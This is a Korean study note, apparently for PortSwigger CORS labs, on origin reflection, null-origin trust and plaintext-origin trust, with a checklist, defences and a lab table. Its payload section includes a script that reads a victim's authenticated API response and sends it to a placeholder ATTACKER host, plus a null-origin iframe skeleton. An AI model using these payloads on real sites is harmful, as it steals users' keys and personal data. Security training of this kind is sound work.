# 교차 출처 리소스 공유 (CORS)

- 원문 주제: Cross-origin resource sharing (CORS)
- 공식 랩 목록: [LABS.md](../../LABS.md#cors)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

CORS는 다른 출처(origin)의 JS가 응답을 읽을 수 있는지 제어하는 규칙이다. 서버가 `Access-Control-Allow-Origin`(ACAO)과 `Access-Control-Allow-Credentials`(ACAC)를 **허술하게** 설정하면, 공격자 사이트가 피해자 자격으로 민감한 응답을 읽을 수 있다.

위험한 설정:

- 요청의 `Origin` 헤더를 **그대로 반사**하면서 `ACAC: true` → 아무 사이트나 인증된 응답을 읽음
- `null` origin을 신뢰 → iframe sandbox 등으로 `Origin: null`을 만들어 우회
- ACAO에 신뢰하는 `http://`(평문) 출처 포함 → MITM으로 그 출처를 장악

## 공격 흐름 / 체크리스트

1. 민감한 데이터를 반환하는 API를 찾는다(API 키, 개인정보 등).
2. 요청에 `Origin` 헤더를 임의 값으로 넣어 응답의 ACAO를 본다.
3. 반사되고 `ACAC: true`면, 공격 페이지에서 fetch로 응답을 읽는다.
4. 반사 안 되면 `null`, 하위 도메인, 평문 출처 신뢰 여부를 시험한다.

## 자주 쓰는 페이로드

```text
# origin 반사 확인
GET /api/key HTTP/1.1
Origin: https://evil.com
→ 응답에 Access-Control-Allow-Origin: https://evil.com 이면 취약

# 공격 페이지에서 인증된 데이터 탈취
<script>
fetch('https://VICTIM/api/key', {credentials:'include'})
  .then(r=>r.text()).then(d=>fetch('https://ATTACKER/?'+encodeURIComponent(d)));
</script>

# null origin (sandbox iframe)
<iframe sandbox="allow-scripts" srcdoc="<script>...fetch...</script>"></iframe>
```

## 방어 방법

- ACAO에 신뢰하는 출처만 **허용 목록**으로 명시한다. 요청 Origin을 그대로 반사하지 않는다.
- 꼭 필요할 때만 `ACAC: true`를 쓰고, 그때 ACAO에 와일드카드/반사/`null`을 쓰지 않는다.
- CORS는 접근 통제가 아니다. 민감한 데이터는 CORS와 별개로 인가 검사를 둔다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [Origin을 그대로 반사하는 기본 CORS 취약점](https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack) |[풀이](01-basic-origin-reflection-attack.md) |
| ⬜ | 🟢 초급 | [null origin을 신뢰하는 CORS 취약점](https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack) |[풀이](02-null-origin-whitelisted-attack.md) |
| ⬜ | 🟡 중급 | [안전하지 않은 프로토콜을 신뢰하는 CORS 취약점](https://portswigger.net/web-security/cors/lab-breaking-https-attack) |[풀이](03-breaking-https-attack.md) |

## 참고

- [PortSwigger — CORS](https://portswigger.net/web-security/cors)
